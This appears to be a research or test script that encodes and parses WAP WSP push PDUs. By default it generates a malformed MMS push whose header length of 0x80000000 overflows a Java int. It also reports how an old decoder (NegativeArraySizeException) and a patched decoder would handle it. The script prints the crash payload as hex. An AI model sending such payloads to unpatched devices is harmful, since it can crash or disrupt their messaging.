import argparse
import sys

TRANSACTION_ID = 0x01
PDU_TYPE_PUSH = 0x06
CONTENT_TYPE_MMS = 0x3E

CANONICAL_WSP = bytes.fromhex("01068880808000BE")


def encode_uintvar(value):
    if value < 0:
        raise ValueError("uintvar is unsigned")
    if value == 0:
        return b"\x00"
    groups = []
    v = value
    while v:
        groups.append(v & 0x7F)
        v >>= 7
    groups.reverse()
    out = bytearray()
    for i, g in enumerate(groups):
        last = i == len(groups) - 1
        out.append(g if last else (g | 0x80))
    return bytes(out)


def decode_uintvar(buf, offset=0):
    value = 0
    consumed = 0
    i = offset
    while i < len(buf):
        b = buf[i]
        i += 1
        consumed += 1
        value = (value << 7) | (b & 0x7F)
        if not (b & 0x80):
            return value, consumed
    raise ValueError("truncated uintvar")


def to_signed32(v):
    v &= 0xFFFFFFFF
    return v - 0x100000000 if v & 0x80000000 else v


def build_wsp_payload(header_length=0x80000000):
    return (
        bytes([TRANSACTION_ID, PDU_TYPE_PUSH])
        + encode_uintvar(header_length)
        + bytes([0x80 | CONTENT_TYPE_MMS])
    )


def parse_wsp(pdu):
    if len(pdu) < 3:
        raise ValueError("PDU too short")

    tid = pdu[0]
    pdu_type = pdu[1]

    raw_len, consumed = decode_uintvar(pdu, 2)
    hdr_len = to_signed32(raw_len)

    ct_off = 2 + consumed
    content_type = None
    if ct_off < len(pdu):
        ct = pdu[ct_off]
        content_type = (
            "0x%02X short-integer application/vnd.wap.mms-message" % (ct & 0x7F)
            if ct & 0x80 and (ct & 0x7F) == CONTENT_TYPE_MMS
            else "0x%02X" % ct
        )

    overflow = raw_len > 0x7FFFFFFF
    if hdr_len < 0:
        old_behaviour = "NegativeArraySizeException %d" % hdr_len
    elif raw_len > 8 * 1024 * 1024:
        old_behaviour = "allocates %d bytes, OutOfMemoryError risk" % raw_len
    else:
        old_behaviour = "allocates %d bytes" % raw_len

    return {
        "transaction_id": tid,
        "pdu_type": pdu_type,
        "header_length_unsigned": raw_len,
        "header_length_bytes": consumed,
        "header_length_signed": hdr_len,
        "content_type": content_type,
        "trailing_bytes": pdu[ct_off + 1:],
        "old_decoder": old_behaviour,
        "patched_decoder": (
            "RuntimeException caught, RESULT_SMS_GENERIC_ERROR"
            if overflow
            else "no exception"
        ),
        "length_ok": not overflow,
    }


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-l", "--header-length", default="0x80000000")
    ap.add_argument("--hex", action="store_true")
    ap.add_argument("--parse", metavar="HEX")
    ap.add_argument("--sweep", action="store_true")
    args = ap.parse_args()

    if args.parse:
        pdu = bytes.fromhex(args.parse.replace(" ", "").replace(":", ""))
        info = parse_wsp(pdu)
        width = max(len(k) for k in info)
        for k, v in info.items():
            print("%-*s %s" % (width, k, v))
        return 0

    if args.sweep:
        cases = [0x00, 0x7F, 0x80, 0x3FFF, 0x7FFFFFFE, 0x7FFFFFFF,
                 0x80000000, 0x80000001, 0xFFFFFFFE, 0xFFFFFFFF]
        print("%-12s%14s  %-20s %s" % ("uintvar", "signed", "bytes", "result"))
        for v in cases:
            pdu = build_wsp_payload(v)
            info = parse_wsp(pdu)
            print("0x%08X   %14d  %-20s %s" % (
                v, info["header_length_signed"], pdu.hex().upper(), info["old_decoder"]))
        return 0

    value = int(args.header_length, 0)
    pdu = build_wsp_payload(value)

    if args.hex:
        print(pdu.hex())
        return 0

    info = parse_wsp(pdu)
    print("bytes            %s (%d)" % (pdu.hex(" ").upper(), len(pdu)))
    print("transaction_id   0x%02X" % info["transaction_id"])
    print("pdu_type         0x%02X push" % info["pdu_type"])
    print("header_length    0x%08X unsigned %d" % (
        info["header_length_unsigned"], info["header_length_unsigned"]))
    print("                 %d uintvar bytes" % info["header_length_bytes"])
    print("as_java_int      %d" % info["header_length_signed"])
    print("content_type     %s" % info["content_type"])
    print("old_decoder      %s" % info["old_decoder"])
    print("patched_decoder  %s" % info["patched_decoder"])
    return 0


if __name__ == "__main__":
    sys.exit(main())
